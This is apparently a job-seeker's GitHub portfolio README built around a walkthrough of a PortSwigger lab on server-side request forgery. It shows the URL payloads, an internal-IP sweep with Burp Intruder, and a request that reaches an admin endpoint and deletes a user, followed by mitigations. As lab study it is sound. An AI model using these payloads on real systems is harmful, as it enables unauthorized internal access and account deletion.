# Cybersecurity Portfolio

Aspiring Cybersecurity Analyst | Focused on Web Security & Vulnerability Exploitation

This repository presents my cybersecurity portfolio, highlighting my technical skills, hands-on projects, and learning progression in the field of offensive security. The purpose of this portfolio is to demonstrate my ability to analyze vulnerabilities, perform exploitation in controlled environments, and document findings in a structured and professional manner.

---

## About Me

My name is Seven, a fresh graduate in Informatics Engineering from Pelita Bangsa University. I have a strong interest in cybersecurity, driven by my curiosity about how the internet works beyond the surface level.

As technology continues to evolve, cyber threats are becoming more sophisticated and exploit existing security gaps. This motivates me to pursue a career in cybersecurity, with the goal of contributing to a safer and more secure digital environment.

I am particularly interested in web application security and malware analysis. I am open to exploring different areas within cybersecurity to deepen my understanding and broaden my skill set.

---

## Technical Skills

### Tools

- **Recon & Scanning:** Nmap, WhatWeb  
- **Web Testing:** Burp Suite, XSStrike  
- **Exploitation:** Metasploit  
- **Network Tools:** Bettercap  
- **Active Directory:** BloodHound

### Programming

* Python (basic)
* Golang (basic)

---

## Project Experience

Below are selected hands-on projects demonstrating my practical skills in vulnerability analysis and exploitation.

---

### Project: Exploiting SSRF — Basic SSRF Against Another Back-End System

**Platform:** PortSwigger Web Security Academy Lab

This project demonstrates how SSRF can be leveraged not only to access internal services, but also to perform internal network enumeration and exploitation.

---

### 1. Introduction

**Objective**
The objective of this project is to exploit a Server-Side Request Forgery (SSRF) vulnerability to access internal network services and perform unauthorized administrative actions.

**Scope**

* Platform: PortSwigger Web Security Academy Lab
* Environment: Controlled and authorized lab environment

**Tools Used**

* Burp Suite (Proxy, Repeater, Intruder)
* Web Browser

---

### 2. Reconnaissance and Scanning

During testing, HTTP traffic was intercepted using Burp Suite.

The following request was identified:

```http
POST /product/stock HTTP/2
```

The request contains a parameter named `stockApi`, which is used by the application to retrieve stock data from a URL.

**Analysis**
Since the application performs server-side requests based on user-controlled input, this indicates a potential Server-Side Request Forgery (SSRF) vulnerability.

---

### 3. Exploitation

#### Step 1 — Confirming SSRF Behavior

The `stockApi` parameter was manipulated to test whether the application could access internal network resources.

**Result**
The response behavior indicated that the server processes requests to internal addresses, confirming the presence of an SSRF vulnerability.

---

#### Step 2 — Accessing Internal Service (URL Encoding)

The payload was modified using URL encoding:

```http
stockApi=http%3A%2F%2F192.168.0.1%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

Decoded:

```http
http://192.168.0.1:8080/product/stock/check?productId=1&storeId=1
```

**Analysis**
This confirms that the application can interact with internal services within the network.

#### Evidence — Internal Service Access

<img width="858" height="723" alt="5" src="https://github.com/user-attachments/assets/b5b7557f-5974-4d22-a815-eac4e2c06d32" />

---

#### Step 3 — Internal Network Enumeration (Intruder)

Burp Intruder was used to scan the internal network:

```http
stockApi=http://192.168.0.§:8080
```

Payload range:

```text
0 – 255
```

**Analysis**
The objective was to identify a valid internal host by observing differences in server responses.

#### Evidence — Intruder Scan

<img width="1452" height="714" alt="7" src="https://github.com/user-attachments/assets/9d6202c1-a5ae-4727-b671-5b509188f599" />


---

#### Step 4 — Identifying Valid Host

From the Intruder results, a valid internal host was identified:

```text
192.168.0.82:8080
```

This host returned a different response compared to others.

---

#### Step 5 — Accessing Admin Panel

The payload was updated:

```http
stockApi=http://192.168.0.82:8080/admin
```

**Result**
The internal admin panel was successfully accessed.

#### Evidence — Admin Panel

<img width="1458" height="717" alt="8" src="https://github.com/user-attachments/assets/6a118e49-081f-4c9c-aef4-0a5b47bf7a75" />


---

#### Step 6 — Executing Exploit

A delete endpoint was identified:

```http
/admin/delete?username=carlos
```

Final payload:

```http
stockApi=http://192.168.0.82:8080/admin/delete?username=carlos
```

**Proof of Concept (PoC)**
The request successfully deleted the user `carlos`.

#### Evidence — Successful Exploit

<img width="1479" height="721" alt="9" src="https://github.com/user-attachments/assets/454a84d5-580e-4399-8eff-032822f17500" />


---

### 4. Post-Exploitation and Privilege Escalation

The SSRF vulnerability allowed access to internal services and administrative functionality without authentication.

This demonstrates that SSRF can:

* Be used for internal network enumeration
* Expose hidden services
* Enable execution of sensitive operations

---

### 5. Reporting and Finalization

**Executive Summary**
A Server-Side Request Forgery (SSRF) vulnerability was identified, allowing access to internal network services and execution of administrative actions.

---

**Impact Assessment**

* Unauthorized access to internal admin panel
* Internal network discovery
* Execution of sensitive operations
* Potential for further exploitation

---

**Recommendations / Mitigation**

* Validate and sanitize user input
* Implement strict domain whitelisting
* Block access to:

  * localhost
  * 127.0.0.1
  * internal IP ranges
* Restrict server-side request functionality
* Implement network segmentation

---

**Lessons Learned**

* SSRF can be used to scan internal networks
* Internal IP enumeration can be performed using Burp Intruder
* URL encoding is important when crafting payloads
* Small response differences can reveal valid internal hosts

---

### Result

* SSRF vulnerability successfully exploited
* Internal host discovered (192.168.0.82)
* Admin panel accessed
* User successfully deleted

---

## Learning Journey

### What I Have Learned

Through hands-on labs and bootcamp training, I have developed a foundational understanding of:

* Reconnaissance and enumeration techniques
* Basic web vulnerability exploitation (including SSRF)
* Effective use of tools such as Nmap and Burp Suite

---

### Challenges

One of the main challenges I face is developing a strong analytical mindset before taking action. In cybersecurity, it is important not only to execute tools but also to understand the reasoning behind each step.

Additionally, learning new tools can be challenging, as it requires a deep understanding of their functionality and use cases.

---

### Problem-Solving Approach

When facing difficulties, I usually:

* Conduct research through documentation, search engines, or video tutorials
* Use AI tools as a support to understand concepts more clearly
* Prefer to study the theory first before applying it in practice

---

### Current Focus

I am currently participating in a cybersecurity bootcamp to strengthen my fundamentals.
After completing the program, I plan to further develop my skills by practicing on platforms such as:

* TryHackMe
* Hack The Box
* Portswigger Lab
* Other CTF-based environments

---

## Personal Background

Outside of cybersecurity, I currently work as a contract employee in an administrative role (Sparepart Admin) at PT. JFE Steel Galvanizing Indonesia, where I manage inventory data and ensure accuracy in spare part tracking.

In my free time, I enjoy playing badminton and mobile games (such as Mobile Legends), which help me maintain a balance between work and continuous learning.
